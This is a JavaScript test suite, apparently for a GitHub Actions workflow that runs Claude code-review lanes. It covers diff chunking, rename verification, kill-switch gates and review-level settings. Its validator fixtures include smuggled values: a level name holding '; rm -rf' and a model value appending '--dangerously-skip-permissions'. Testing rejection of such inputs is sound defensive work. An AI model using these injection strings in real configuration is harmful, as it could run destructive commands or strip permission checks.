  const coverage = async (reads) =>
    JSON.parse(
      (
        await extractChunks(
          reads.map((n) => ({
            findings: 0,
            files_read: n,
            summary: "S",
            comments: [],
          })),
          {
            CHUNK_FILES: cut.files,
            WHOLE_FILES: fullDiff.files,
            SCOPE_BYTES: fullDiff.bytes,
            COPIES: fullDiff.copies,
            RENAMES: fullDiff.renames,
            EXCLUDED: cut.excluded,
          },
        )
      ).review,
    ).coverage;
  assert.deepEqual(await coverage([40, 10]), {
    read: 250,
    changed: 250,
    renames: 200,
  });
  assert.deepEqual(await coverage([40, 9]), {
    read: 249,
    changed: 250,
    renames: 200,
  });
});

test("a diff still over the file cap past its renames is partial", async () => {
  // One edited file more than the chunk ceiling's chunks hold needs one
  // chunk more than the leg has.
  const edited =
    Number(workflow.env.MAX_CHUNKS) * Number(workflow.env.MAX_CHUNK_FILES) + 1;
  const repo = movesRepo(200, edited);
  const work = repo.clone();
  const fullDiff = runLegStep(
    repo,
    work,
    key,
    "full-diff",
    fullDiffEnv(repo),
  ).out;
  assert.equal(fullDiff.renames, "200");
  const cut = runLegStep(
    repo,
    work,
    key,
    "split",
    splitEnv(standInSplitter(repo.dir), fullDiff),
  ).out;
  assert.equal(cut.chunks, "1");
  const extracted = await extract(
    {
      structured: JSON.stringify({
        findings: 0,
        files_read: edited,
        summary: "S",
        comments: [],
      }),
    },
    {
      WHOLE_FILES: fullDiff.files,
      SCOPE_DIFF: path.join(work, ".claude-lane/pr.diff"),
      SCOPE_BYTES: fullDiff.bytes,
      COPIES: fullDiff.copies,
      RENAMES: fullDiff.renames,
      CHUNKS: cut.chunks,
      EXCLUDED: cut.excluded ?? "",
    },
  );
  // At the ceiling's file count the diff can also be over one review's bytes.
  const bytes = Number(fullDiff.bytes);
  assert.deepEqual(JSON.parse(extracted.review).coverage, {
    read: 200 + edited,
    changed: 200 + edited,
    renames: 200,
    over_files: edited,
    ...(bytes > Number(workflow.env.READ_BUDGET) ? { over_budget: bytes } : {}),
  });
});

test("the extract step counts renames only where the split step left exactly them out", async () => {
  const review = (n) => ({
    findings: 0,
    files_read: n,
    summary: "S",
    comments: [],
  });
  const coverage = async (env) =>
    JSON.parse(
      (
        await extractChunks([review(2), review(2)], {
          WHOLE_FILES: "7",
          COPIES: "1",
          RENAMES: "2",
          EXCLUDED: "3",
          ...env,
        })
      ).review,
    ).coverage;
  assert.deepEqual(await coverage({}), { read: 7, changed: 7, renames: 2 });
  // The split left out only the copies: nothing counts past the chunks.
  assert.deepEqual(await coverage({ EXCLUDED: "1" }), { read: 4, changed: 7 });
  // More renames than files in scope count none.
  assert.deepEqual(await coverage({ RENAMES: "9", EXCLUDED: "10" }), {
    read: 4,
    changed: 7,
  });
});

test("a copy group and verified renames together count every changed file once", async () => {
  // 3 renames, a copy group of 3 (its first path read, 2 copies) and one
  // edited file: 7 changed, of which the review reads 2.
  const repo = renameRepo(
    (write) => {
      for (const i of [0, 1, 2]) write(`docs/guide-${i}.md`, `guide ${i}\n`);
      for (const p of ["a", "b", "c"]) write(`${p}/lib.mjs`, "old\n");
      write("src/main.js", "main v1\n");
    },
    ({ write, move }) => {
      for (const i of [0, 1, 2])
        move(`docs/guide-${i}.md`, `docs/manual/guide-${i}.md`);
      for (const p of ["a", "b", "c"]) write(`${p}/lib.mjs`, "synced\n");
      write("src/main.js", "main v2\n");
    },
  );
  const work = repo.clone();
  const fullDiff = runLegStep(
    repo,
    work,
    key,
    "full-diff",
    fullDiffEnv(repo),
  ).out;
  assert.equal(fullDiff.files, "7");
  assert.equal(fullDiff.copies, "2");
  assert.equal(fullDiff.renames, "3");
  const cut = runLegStep(
    repo,
    work,
    key,
    "split",
    splitEnv(path.join(repo.dir, "no-source"), fullDiff),
  ).out;
  assert.equal(cut.chunks, "1");
  const prompt = fs.readFileSync(
    (
      await composeOutputs({
        SCOPE: "whole",
        COPIES: fullDiff.copies,
        RENAMES: fullDiff.renames,
        CHUNKS: cut.chunks,
      })
    )["prompt-file"],
    "utf8",
  );
  assert.match(prompt, /^IDENTICAL FILES: /mu);
  assert.match(prompt, /^RENAMED FILES: /mu);
  const coverage = async (filesRead) =>
    JSON.parse(
      (
        await extract(
          {
            structured: JSON.stringify({
              findings: 0,
              files_read: filesRead,
              summary: "S",
              comments: [],
            }),
          },
          {
            WHOLE_FILES: fullDiff.files,
            SCOPE_DIFF: path.join(work, ".claude-lane/pr.diff"),
            SCOPE_BYTES: fullDiff.bytes,
            COPIES: fullDiff.copies,
            RENAMES: fullDiff.renames,
            CHUNKS: cut.chunks,
          },
        )
      ).review,
    ).coverage;
  assert.deepEqual(await coverage(2), { read: 7, changed: 7, renames: 3 });
  // The first path unread: one short.
  assert.deepEqual(await coverage(1), { read: 6, changed: 7, renames: 3 });
});

test("the split, compose and extract steps read the full-diff step's renames, in every leg", () => {
  const job = key;
  for (const s of ["split", "compose", "extract"])
    assert.equal(
      step(job, s).env.RENAMES,
      `\${{ steps.full-diff.outputs.renames }}`,
      `${job.name} ${s}`,
    );
});

// Lists the renames the full-diff step verified for `repo`, sorted.
function verifiedRenames(repo, job = key, env = {}) {
  const work = repo.clone();
  const { out } = runLegStep(
    repo,
    work,
    job,
    "full-diff",
    fullDiffEnv(repo, env),
  );
  const file = path.join(work, ".claude-lane/renames.txt");
  return {
    out,
    work,
    list: fs.existsSync(file)
      ? fs.readFileSync(file, "utf8").trim().split("\n").sort()
      : [],
  };
}

test("a rename at a path that is not plain, or over 500 characters, is an ordinary file, in every leg", () => {
  const long = `${Array.from({ length: 5 }, (_, i) => `${i}`.repeat(100)).join("/")}/f.md`;
  assert.ok(long.length > 500);
  const moves = [
    ["docs/plain.md", "docs/moved/plain.md"],
    ["docs/my guide.md", "docs/moved/my guide.md"],
    ["docs/t\tx.md", "docs/moved/t\tx.md"],
    ["docs/n\nx.md", "docs/moved/n\nx.md"],
    ["docs/é.md", "docs/moved/é.md"],
    [long, `moved/${long}`],
  ];
  const repo = renameRepo(
    (write) => {
      for (const [from] of moves) write(from, `content of ${from}\n`);
    },
    ({ move }) => {
      for (const [from, to] of moves) move(from, to);
    },
  );
  const job = key;
  const { out, list } = verifiedRenames(repo, job);
  assert.deepEqual(list, ["docs/plain.md\tdocs/moved/plain.md"], job.name);
  assert.equal(out.renames, "1", job.name);
});

// A base holding `O` and `O b/R`: moving `O` unchanged to `R b/O b/R` and
// deleting `O b/R` gives both sections the header
// `diff --git a/O b/R b/O b/R`. 45 edited files put the diff over the file
// cap, so the split step cuts it.
test("a rename whose section header another section shares leaves no section out of the review", () => {
  const repo = renameRepo(
    (write) => {
      write("O", "moved unchanged\n");
      write("O b/R", "deleted whole\n");
      for (let i = 0; i < 45; i++) write(`src/f${i}.js`, `v1 ${i}\n`);
    },
    ({ write, move, remove }) => {
      move("O", "R b/O b/R");
      remove("O b/R");
      for (let i = 0; i < 45; i++) write(`src/f${i}.js`, `v2 ${i}\n`);
    },
  );
  const { out, list, work } = verifiedRenames(repo);
  assert.deepEqual(list, []);
  assert.equal(out.renames, "0");
  const header = "diff --git a/O b/R b/O b/R";
  const diff = fs.readFileSync(path.join(work, ".claude-lane/pr.diff"), "utf8");
  assert.equal(diff.split("\n").filter((l) => l === header).length, 2);
  const cut = runLegStep(
    repo,
    work,
    key,
    "split",
    splitEnv(standInSplitter(repo.dir), out),
  ).out;
  assert.equal(cut.excluded, "0");
  const chunked = Array.from({ length: Number(cut.chunks) }, (_, k) =>
    fs.readFileSync(
      path.join(work, step(key, "split").env.CHUNK_DIR, `chunk-${k + 1}.patch`),
      "utf8",
    ),
  ).join("");
  assert.equal(chunked.split("\n").filter((l) => l === header).length, 2);
  assert.match(chunked, /^deleted file mode 100644$/mu);
});

test("a move into a path that runs, loads or publishes the file is an ordinary file, in every leg", () => {
  const into = [
    "plugins/p/SKILL.md",
    "plugins/p/skills/a/notes.md",
    "plugins/p/agents/a.md",
    "plugins/p/commands/c.md",
    "plugins/p/hooks/h.md",
    "plugins/p/.claude-plugin/plugin.json",
    "x/.claude/notes.md",
    "CLAUDE.md",
    "docs/AGENTS.md",
    "tests/conftest.py",
    "web/vite.config.js",
    "web/a.config.mjs",
    "web/b.config.cjs",
    "web/c.config.ts",
    ".devcontainer/devcontainer.json",
    ".vscode/settings.json",
    "web/.npmrc",
    "build/Makefile",
    "docker/Dockerfile.dev",
    "docs/CODEOWNERS",
    "web/package.json",
    "pyproject.toml",
  ];
  const moves = [
    ...into.map((to, i) => [`src/m${i}.txt`, to]),
    // From a loader path out to an ordinary one.
    ["plugins/q/agents/old.md", "docs/old.md"],
    // A document between two ordinary directories: still verified.
    ["docs/a/x.md", "guides/b/x.md"],
  ];
  const repo = renameRepo(
    (write) => {
      for (const [from] of moves) write(from, `content of ${from}\n`);
    },
    ({ move }) => {
      for (const [from, to] of moves) move(from, to);
    },
  );
  assert.match(workflow.env.RENAME_HELD_PATHS, /^\*\*\/SKILL\.md$/mu);
  for (const job of [key, subscription, fallback]) {
    assert.equal(job.env?.RENAME_HELD_PATHS, undefined, job.name);
    for (const s of job.steps)
      assert.equal(s.env?.RENAME_HELD_PATHS, undefined, s.name);
    const { list } = verifiedRenames(repo, job);
    assert.deepEqual(list, ["docs/a/x.md\tguides/b/x.md"], job.name);
  }
});

// A verified rename needs both paths to end in an extension of
// RENAME_INERT_EXTENSIONS: documentation and static media. Everything else,
// whatever its name, is read as an ordinary file.
test("only a move of documentation or static media between paths outside the held paths is verified, in every leg", () => {
  const notInert = [
    "setup.py",
    "pkg/__init__.py",
    ".gitmodules",
    ".pre-commit-config.yaml",
    "Directory.Build.props",
    "Jenkinsfile",
    "justfile",
    "web/.eslintrc.js",
    "config/.env",
    "img/logo.svg",
    "bin/noext",
  ];
  // Documents under a held path, at the root and deeper.
  const held = [
    "SKILL.md",
    "plugins/p/skills/s/SKILL.md",
    "CLAUDE.md",
    "sub/CLAUDE.md",
    "AGENTS.md",
    "commands/x.md",
    "plugins/p/commands/x.md",
    "agents/x.md",
    "plugins/p/agents/x.md",
    "skills/notes.md",
    "hooks/x.md",
    ".claude/x.md",
    "plugins/p/.claude-plugin/x.md",
    ".github/x.md",
    "GEMINI.md",
    "sub/GEMINI.md",
    "CLAUDE.local.md",
    "docs/copilot-instructions.md",
    "rules/x.md",
    ".cursor/rules/x.md",
    "instructions/x.md",
    "prompts/x.md",
    "output-styles/x.md",
    "requirements.txt",
    "py/requirements-dev.txt",
    "constraints.txt",
    "CMakeLists.txt",
    "src/CMakeLists.txt",
  ];
  const moves = [
    ...notInert.map((to, i) => [`docs/n${i}.md`, to]),
    ...held.map((to, i) => [`docs/h${i}.md`, to]),
    // A file of another kind renamed to a document.
    ["tools/run.py", "docs/run.md"],
    // Verified: documents and images, the extension in any case.
    ["docs/a.md", "guides/a.md"],
    ["img/photo.png", "assets/photo.png"],
    ["docs/B.MD", "guides/B.MD"],
  ];
  // A comment line: git parses a .gitmodules in the work tree as config.
  const repo = renameRepo(
    (write) => {
      for (const [from] of moves) write(from, `# content of ${from}\n`);
    },
    ({ move }) => {
      for (const [from, to] of moves) move(from, to);
    },
  );
  assert.match(workflow.env.RENAME_INERT_EXTENSIONS, /^md$/mu);
  assert.doesNotMatch(workflow.env.RENAME_INERT_EXTENSIONS, /^svg$/mu);
  for (const job of [key, subscription, fallback]) {
    assert.equal(job.env?.RENAME_INERT_EXTENSIONS, undefined, job.name);
    for (const s of job.steps)
      assert.equal(s.env?.RENAME_INERT_EXTENSIONS, undefined, s.name);
    const { list } = verifiedRenames(repo, job);
    assert.deepEqual(
      list,
      [
        "docs/B.MD\tguides/B.MD",
        "docs/a.md\tguides/a.md",
        "img/photo.png\tassets/photo.png",
      ],
      job.name,
    );
  }
});

// 3 files to read (a copy group's first path and 2 edits), 4 copies and 5
// verified renames: 12 changed.
test("the model gets the files it must read and the exact files_read a complete review returns", async () => {
  const repo = renameRepo(
    (write) => {
      for (const p of ["a", "b", "c", "d", "e"]) write(`${p}/lib.mjs`, "old\n");
      for (const i of [0, 1]) write(`src/e${i}.js`, `e${i} v1\n`);
      for (const i of [0, 1, 2, 3, 4]) write(`docs/g${i}.md`, `g${i}\n`);
    },
    ({ write, move }) => {
      for (const p of ["a", "b", "c", "d", "e"])
        write(`${p}/lib.mjs`, "synced\n");
      for (const i of [0, 1]) write(`src/e${i}.js`, `e${i} v2\n`);
      for (const i of [0, 1, 2, 3, 4])
        move(`docs/g${i}.md`, `docs/moved/g${i}.md`);
    },
  );
  const { out, work } = verifiedRenames(repo);
  assert.equal(out.files, "12");
  assert.equal(out.copies, "4");
  assert.equal(out.renames, "5");
  assert.equal(out["to-read"], "3");
  assert.equal(
    fs.readFileSync(path.join(work, ".claude-lane/to-read.txt"), "utf8"),
    "a/lib.mjs\nsrc/e0.js\nsrc/e1.js\n",
  );
  const prompt = fs.readFileSync(
    (
      await composeOutputs({
        SCOPE: "whole",
        COPIES: out.copies,
        RENAMES: out.renames,
        TO_READ: out["to-read"],
        CHUNKS: "1",
      })
    )["prompt-file"],
    "utf8",
  );
  assert.match(
    prompt,
    /^TO READ: \.claude-lane\/to-read\.txt lists the 3 files /mu,
  );
  assert.match(prompt, /a review that read all of them returns files_read 3/u);
  assert.doesNotMatch(prompt, /files_read counts the first path only/u);
  const coverage = async (filesRead) =>
    JSON.parse(
      (
        await extract(
          {
            structured: JSON.stringify({
              findings: 0,
              files_read: filesRead,
              summary: "S",
              comments: [],
            }),
          },
          {
            WHOLE_FILES: out.files,
            SCOPE_DIFF: path.join(work, ".claude-lane/pr.diff"),
            SCOPE_BYTES: out.bytes,
            COPIES: out.copies,
            RENAMES: out.renames,
            CHUNKS: "1",
          },
        )
      ).review,
    ).coverage;
  assert.deepEqual(await coverage(3), { read: 12, changed: 12, renames: 5 });
  assert.deepEqual(await coverage(2), { read: 11, changed: 12, renames: 5 });
  // A count past the files to read is clamped to them.
  assert.deepEqual(await coverage(12), { read: 12, changed: 12, renames: 5 });
  assert.deepEqual(await coverage(99), { read: 12, changed: 12, renames: 5 });
  // With no copies or renames there is no list and no statement.
  const plain = verifiedRenames(
    renameRepo(
      (write) => write("a.js", "1\n"),
      ({ write }) => write("a.js", "2\n"),
    ),
  );
  assert.equal(plain.out["to-read"], undefined);
  assert.equal(
    fs.existsSync(path.join(plain.work, ".claude-lane/to-read.txt")),
    false,
  );
});

test("the compose step reads the full-diff step's to-read count, in every leg", () => {
  const job = key;
  assert.equal(
    step(job, "compose").env.TO_READ,
    `\${{ steps.full-diff.outputs.to-read }}`,
    job.name,
  );
});

const KILL_GATE =
  "&& (!inputs.kill-switch || needs.check-kill-switch.outputs.proceed == 'true')";
const KILLED_JOBS = () => [
  workflow.jobs["check-key-credit"],
  key,
  subscription,
  fallback,
];
// Every gate fixture the lane's other tests use: a pull_request run, a
// workflow_run run on the read's facts, and the runs each turns away.
const GATE_RUNS = [
  [PR, {}, {}],
  [
    withPr((g) => {
      g.event.pull_request.draft = true;
    }),
    {},
    {},
  ],
  [
    withPr((g) => {
      g.event.pull_request.head.repo.full_name = "fork/r";
    }),
    {},
    {},
  ],
  [
    withPr((g) => {
      g.actor = "dependabot[bot]";
    }),
    {},
    {},
  ],
  [WR, WR_INPUTS, READ],
  [WR, WR_INPUTS, { ...READ, proceed: "false" }],
];
const gateNeeds = (read, kill) => ({
  "check-kill-switch": kill,
  "resolve-pull-request": { result: "success", outputs: read },
  "check-key-credit": { result: "success", outputs: {} },
  "review-key": {
    result: "success",
    outputs: { handoff: "true", "next-leg": "subscription" },
  },
  "review-subscription": {
    result: "success",
    outputs: { handoff: "true", "next-leg": "fallback" },
  },
});
const gate = (expression, github, inputs, read, kill) =>
  Boolean(
    evaluate(expression, {
      github,
      inputs: {
        "allowed-bot-sender-ids": "",
        "dispatcher-actor-ids": "",
        ...inputs,
      },
      needs: gateNeeds(read, kill),
    }),
  );

test("the kill-switch job runs only when the caller sets kill-switch, holds no secret and reads the caller's switches", () => {
  const job = workflow.jobs["check-kill-switch"];
  assert.equal(Boolean(evaluate(job.if, { inputs: {} })), false);
  assert.equal(
    Boolean(evaluate(job.if, { inputs: { "kill-switch": false } })),
    false,
  );
  assert.equal(
    Boolean(evaluate(job.if, { inputs: { "kill-switch": true } })),
    true,
  );
  assert.equal(job.needs, undefined);
  assert.deepEqual(job.permissions, { contents: "read" });
  assert.doesNotMatch(JSON.stringify(job), /secrets\./u);
  const kill = step(job, "kill");
  assert.equal(kill.uses, "$/.github/actions/check-kill-switch");
  assert.equal(kill.with.value, `\${{ vars.CLAUDE_LANES_DISABLED }}`);
  assert.equal(
    kill.with["repo-value"],
    `\${{ vars.CLAUDE_LANES_REPO_DISABLED }}`,
  );
  const input = workflow.on.workflow_call.inputs["kill-switch"];
  assert.equal(input.type, "boolean");
  assert.equal(input.default, false);
});

// Each lane's own switch: the variable claude-code-plugins' review callers set.
const LANE_SWITCHES = [
  ["code", "CLAUDE_REVIEW_DISABLED", "CLAUDE_SECURITY_REVIEW_DISABLED"],
  ["security", "CLAUDE_SECURITY_REVIEW_DISABLED", "CLAUDE_REVIEW_DISABLED"],
];

test("the kill-switch job proceeds only when both switches proceed and the lane's own switch is not true", () => {
  const proceed = workflow.jobs["check-kill-switch"].outputs.proceed;
  for (const [lane, own, other] of LANE_SWITCHES) {
    const at = (switches, vars = {}) =>
      evaluate(proceed, {
        inputs: { lane },
        steps: { kill: { outputs: switches } },
        vars,
      });
    assert.equal(at({ proceed: "true" }), "true", lane);
    assert.equal(at({ proceed: "true" }, { [own]: "false" }), "true", lane);
    assert.equal(at({ proceed: "true" }, { [own]: "" }), "true", lane);
    assert.equal(at({ proceed: "true" }, { [own]: "true" }), "false", lane);
    // The other lane's switch does not stop this lane.
    assert.equal(at({ proceed: "true" }, { [other]: "true" }), "true", lane);
    // A switch that stops, or a failed step that left no output.
    assert.equal(at({ proceed: "false" }), "false", lane);
    assert.equal(at({}), "false", lane);
    assert.equal(at({ proceed: "false" }, { [own]: "false" }), "false", lane);
  }
});

test("the kill-switch notice names every stop, and only a stop, with the lane's own switch", () => {
  const { spawnSync } = require("node:child_process");
  const report = workflow.jobs["check-kill-switch"].steps.find(
    (s) => s.name === "Report the kill switch",
  );
  for (const [lane, own, other] of LANE_SWITCHES) {
    const reports = (switches, vars = {}) =>
      Boolean(
        evaluate(report.if, {
          inputs: { lane },
          steps: { kill: { outputs: switches } },
          vars,
        }),
      );
    assert.equal(reports({ proceed: "true" }), false, lane);
    assert.equal(
      reports({ proceed: "true" }, { [other]: "true" }),
      false,
      lane,
    );
    assert.equal(reports({ proceed: "false" }), true, lane);
    assert.equal(reports({}), true, lane);
    assert.equal(reports({ proceed: "true" }, { [own]: "true" }), true, lane);
    const env = {
      PATH: process.env.PATH,
      REASON: "ok",
      CAUSE: "ok",
      LANE: lane,
      CODE_SWITCH: lane === "code" ? "true" : "false",
      SECURITY_SWITCH: lane === "security" ? "true" : "false",
    };
    assert.equal(report.env.CODE_SWITCH, `\${{ vars.CLAUDE_REVIEW_DISABLED }}`);
    assert.equal(
      report.env.SECURITY_SWITCH,
      `\${{ vars.CLAUDE_SECURITY_REVIEW_DISABLED }}`,
    );
    const result = spawnSync("bash", ["-e", "-c", report.run], {
      env,
      encoding: "utf8",
    });
    assert.equal(result.status, 0, result.stderr);
    const review = lane === "security" ? "security review" : "review";
    assert.equal(
      result.stdout,
      `::notice::a kill switch stops this ${review} (lanes: ok cause ok, ${own}: true)\n`,
    );
  }
});

test("with kill-switch unset or false every gate reads as it did without the switch", () => {
  const skipped = { result: "skipped", outputs: {} };
  for (const job of KILLED_JOBS()) {
    const parts = job.if.split(KILL_GATE);
    assert.equal(parts.length, 2, `${job.name} carries the kill gate once`);
    const without = parts.join("");
    for (const [github, inputs, read] of GATE_RUNS) {
      for (const killSwitch of [undefined, false]) {
        const withInputs =
          killSwitch === undefined
            ? inputs
            : { ...inputs, "kill-switch": killSwitch };
        assert.equal(
          gate(job.if, github, withInputs, read, skipped),
          gate(without, github, inputs, read, skipped),
          `${job.name}: ${JSON.stringify(withInputs)}`,
        );
      }
    }
    // The fixtures include runs that pass, so the comparison is not all false.
    assert.equal(
      gate(job.if, PR, {}, {}, skipped) ||
        gate(job.if, WR, WR_INPUTS, READ, skipped),
      true,
      job.name,
    );
  }
});

test("every job that needs the kill-switch job opens its gate with a status function, so its skip skips nothing", () => {
  const dependents = Object.entries(workflow.jobs).filter(([, job]) =>
    [job.needs].flat().includes("check-kill-switch"),
  );
  assert.deepEqual(dependents.map(([name]) => name).sort(), [
    "check-key-credit",
    "review-fallback",
    "review-key",
    "review-subscription",
  ]);
  for (const [name, job] of dependents) {
    assert.match(String(job.if), /!cancelled\(\)|always\(\)/u, name);
  }
});

test("with kill-switch set, each switch stops check-key-credit and every model job, and only proceed=true lets them run", () => {
  for (const job of KILLED_JOBS()) {
    for (const [github, inputs, read] of [
      [PR, {}, {}],
      [WR, WR_INPUTS, READ],
    ]) {
      const on = { ...inputs, "kill-switch": true };
      assert.equal(
        gate(job.if, github, on, read, {
          result: "success",
          outputs: { proceed: "true" },
        }),
        true,
        job.name,
      );
      for (const kill of [
        { result: "success", outputs: { proceed: "false" } },
        { result: "failure", outputs: {} },
        { result: "success", outputs: { proceed: "" } },
      ]) {
        assert.equal(
          gate(job.if, github, on, read, kill),
          false,
          `${job.name}: ${JSON.stringify(kill)}`,
        );
      }
    }
  }
  // Each switch, through the action and the job's output, to the key job.
  const { checkKillSwitch } = require("../actions/check-kill-switch/check.cjs");
  const proceed = workflow.jobs["check-kill-switch"].outputs.proceed;
  for (const [lane, own, other] of LANE_SWITCHES) {
    for (const [org, repo, vars, runs] of [
      ["false", "false", {}, true],
      ["true", "false", {}, false],
      ["false", "true", {}, false],
      ["", "", {}, false],
      ["false", "false", { [own]: "true" }, false],
      ["false", "false", { [other]: "true" }, true],
    ]) {
      const output = evaluate(proceed, {
        inputs: { lane },
        steps: { kill: { outputs: checkKillSwitch(org, repo) } },
        vars,
      });
      assert.equal(
        gate(
          key.if,
          PR,
          { lane, "kill-switch": true },
          {},
          { result: "success", outputs: { proceed: output } },
        ),
        runs,
        JSON.stringify({ lane, org, repo, vars }),
      );
    }
  }
});

const NO_EXPLICIT = { MODEL: "", EFFORT: "", MAX_TURNS: "" };
const ran = (outputs) => [outputs.model, outputs.effort, outputs["max-turns"]];
const composeFails = async (env, pattern) => {
  await assert.rejects(
    composeOutputs({ ...NO_EXPLICIT, ...env }),
    pattern,
    JSON.stringify(env),
  );
};

test("model, effort and max-turns default to empty, so the review level fills them", () => {
  for (const name of ["model", "effort", "max-turns", "review-level"]) {
    assert.equal(workflow.on.workflow_call.inputs[name].default, "", name);
  }
});

test("each built-in level runs its model, effort and turn budget", async () => {
  for (const [level, expected] of [
    ["quick", ["sonnet", "high", "75"]],
    ["standard", ["opus", "high", "75"]],
    ["deep", ["opus", "xhigh", "75"]],
  ]) {
    const outputs = await composeOutputs({
      ...NO_EXPLICIT,
      REVIEW_LEVEL_INPUT: level,
    });
    assert.deepEqual(ran(outputs), expected, level);
    assert.deepEqual(outputs.errors, [], level);
  }
  // A caller that passes nothing, or an explicitly empty value, runs standard.
  assert.deepEqual(ran(await composeOutputs(NO_EXPLICIT)), [
    "opus",
    "high",
    "75",
  ]);
});

test("the level comes from review-level, else CLAUDE_REVIEW_LEVEL, else standard, in every leg", async () => {
  const job = key;
  const compose = step(job, "compose");
  assert.equal(
    compose.env.REVIEW_LEVEL_INPUT,
    `\${{ inputs.review-level }}`,
    job.name,
  );
  assert.equal(
    compose.env.REVIEW_LEVEL_VARIABLE,
    `\${{ vars.CLAUDE_REVIEW_LEVEL }}`,
    job.name,
  );
  assert.equal(
    compose.env.REVIEW_LEVELS,
    `\${{ vars.CLAUDE_REVIEW_LEVELS }}`,
    job.name,
  );
  assert.equal(
    compose.env.LEVELS_DIR,
    `\${{ steps.levels.outputs.dir }}`,
    job.name,
  );
  const ids = job.steps.map((s) => s.id);
  assert.equal(ids.indexOf("levels") + 1, ids.indexOf("compose"), job.name);
  assert.equal(
    step(job, "levels").uses,
    "$/.github/actions/review-levels",
    job.name,
  );
  assert.equal(step(job, "levels").if, step(job, "compose").if, job.name);
  const level = async (input, variable) =>
    ran(
      await composeOutputs(
        {
          ...NO_EXPLICIT,
          REVIEW_LEVEL_INPUT: input,
          REVIEW_LEVEL_VARIABLE: variable,
        },
        job,
      ),
    );
  assert.deepEqual(await level("deep", "quick"), ["opus", "xhigh", "75"]);
  assert.deepEqual(await level("", "quick"), ["sonnet", "high", "75"]);
  assert.deepEqual(await level("", ""), ["opus", "high", "75"]);
});

test("an explicit model, effort or max-turns wins over the level, and model-args wins over both", async () => {
  assert.deepEqual(
    ran(
      await composeOutputs({
        ...NO_EXPLICIT,
        REVIEW_LEVEL_INPUT: "deep",
        MODEL: "sonnet",
      }),
    ),
    ["sonnet", "xhigh", "75"],
  );
  assert.deepEqual(
    ran(
      await composeOutputs({
        REVIEW_LEVEL_INPUT: "quick",
        MODEL: "opus",
        EFFORT: "max",
        MAX_TURNS: "40",
      }),
    ),
    ["opus", "max", "40"],
  );
  assert.deepEqual(
    ran(await composeOutputs({ ...NO_EXPLICIT, MAX_TURNS: "12" })),
    ["opus", "high", "12"],
  );
  assert.deepEqual(
    ran(
      await composeOutputs({
        REVIEW_LEVEL_INPUT: "deep",
        MODEL: "haiku",
        EFFORT: "low",
        MAX_TURNS: "9",
        MODEL_ARGS: "--model sonnet --max-turns 30 --effort medium",
      }),
    ),
    ["sonnet", "medium", "30"],
  );
  // model-args without --model or --effort takes them from the level.
  assert.deepEqual(
    ran(
      await composeOutputs({
        ...NO_EXPLICIT,
        REVIEW_LEVEL_INPUT: "deep",
        MODEL_ARGS: "--max-turns 20",
      }),
    ),
    ["opus", "xhigh", "20"],
  );
  assert.deepEqual(
    ran(
      await composeOutputs({
        ...NO_EXPLICIT,
        REVIEW_LEVEL_INPUT: "deep",
        MODEL_ARGS: "--model sonnet --max-turns 20",
      }),
    ),
    ["sonnet", "xhigh", "20"],
  );
  // ...unless an explicit input sets it.
  assert.deepEqual(
    ran(
      await composeOutputs({
        ...NO_EXPLICIT,
        REVIEW_LEVEL_INPUT: "deep",
        EFFORT: "low",
        MODEL_ARGS: "--model sonnet --max-turns 20",
      }),
    ),
    ["sonnet", "low", "20"],
  );
});

test("CLAUDE_REVIEW_LEVELS replaces a level's fields or adds a level", async () => {
  for (const [input, variable, levels, expected] of [
    ["", "", '{"standard":{"model":"sonnet"}}', ["sonnet", "high", "75"]],
    ["deep", "", '{"deep":{"max-turns":120}}', ["opus", "xhigh", "120"]],
    [
      "thorough",
      "",
      '{"thorough":{"model":"opus","effort":"max","max-turns":"150"}}',
      ["opus", "max", "150"],
    ],
    [
      "",
      "thorough",
      '{"thorough":{"model":"opus","effort":"max","max-turns":150}}',
      ["opus", "max", "150"],
    ],
    // An override of another level leaves the chosen one as built in.
    ["quick", "", '{"deep":{"effort":"max"}}', ["sonnet", "high", "75"]],
  ]) {
    const outputs = await composeOutputs({
      ...NO_EXPLICIT,
      REVIEW_LEVEL_INPUT: input,
      REVIEW_LEVEL_VARIABLE: variable,
      REVIEW_LEVELS: levels,
    });
    assert.deepEqual(ran(outputs), expected, levels);
    assert.deepEqual(outputs.errors, [], levels);
  }
});

// A malformed variable runs the built-in default and names the field in an
// ::error:: annotation; the variable's own text never reaches the log.
const MALFORMED_LEVELS = [
  ["{not json", "CLAUDE_REVIEW_LEVELS is not JSON."],
  ["[]", "CLAUDE_REVIEW_LEVELS must be a JSON object of levels."],
  ["null", "CLAUDE_REVIEW_LEVELS must be a JSON object of levels."],
  ['"deep"', "CLAUDE_REVIEW_LEVELS must be a JSON object of levels."],
  [
    '{"standard":"sonnet"}',
    "CLAUDE_REVIEW_LEVELS level standard must be an object.",
  ],
  [
    '{"Standard; rm -rf":{"model":"sonnet"}}',
    "CLAUDE_REVIEW_LEVELS has a level name that is not lower-case kebab of at most 32 characters.",
  ],
  [
    '{"standard":{"temperature":"1"}}',
    "CLAUDE_REVIEW_LEVELS level standard has a field other than model, effort, max-turns.",
  ],
  [
    '{"standard":{"model":"sonnet --dangerously-skip-permissions"}}',
    "CLAUDE_REVIEW_LEVELS level standard: The model must be a model alias or ID.",
  ],
  [
    '{"standard":{"model":""}}',
    "CLAUDE_REVIEW_LEVELS level standard: The model must be a model alias or ID.",
  ],
  [
    '{"standard":{"effort":"extreme"}}',
    "CLAUDE_REVIEW_LEVELS level standard: The effort must be low, medium, high, xhigh or max.",
  ],
  ...['"abc"', "0", "-5", "7.5", "1000000", "true"].map((turns) => [
    `{"standard":{"max-turns":${turns}}}`,
    "CLAUDE_REVIEW_LEVELS level standard: max-turns must be a whole number from 1 to 999999.",
  ]),
  [
    '{"thorough":{"model":"opus","effort":"max"}}',
    "CLAUDE_REVIEW_LEVELS level thorough is new, so it needs max-turns.",
  ],
];

test("a malformed CLAUDE_REVIEW_LEVELS runs the built-in levels and names the field in an ::error:: annotation, in every leg", async () => {
  const job = key;
  for (const [levels, message] of MALFORMED_LEVELS) {
    const outputs = await composeOutputs(
      { ...NO_EXPLICIT, REVIEW_LEVELS: levels },
      job,
    );
    assert.deepEqual(ran(outputs), ["opus", "high", "75"], levels);
    assert.deepEqual(
      outputs.errors,
      [`${message} The built-in levels are used instead.`],
      levels,
    );
  }
  // The whole override is dropped, not just its bad level.
  const outputs = await composeOutputs({
    ...NO_EXPLICIT,
    REVIEW_LEVEL_VARIABLE: "quick",
    REVIEW_LEVELS: '{"quick":{"model":"opus"},"deep":{"effort":"extreme"}}',
  });
  assert.deepEqual(ran(outputs), ["sonnet", "high", "75"]);
  assert.equal(outputs.errors.length, 1);
});

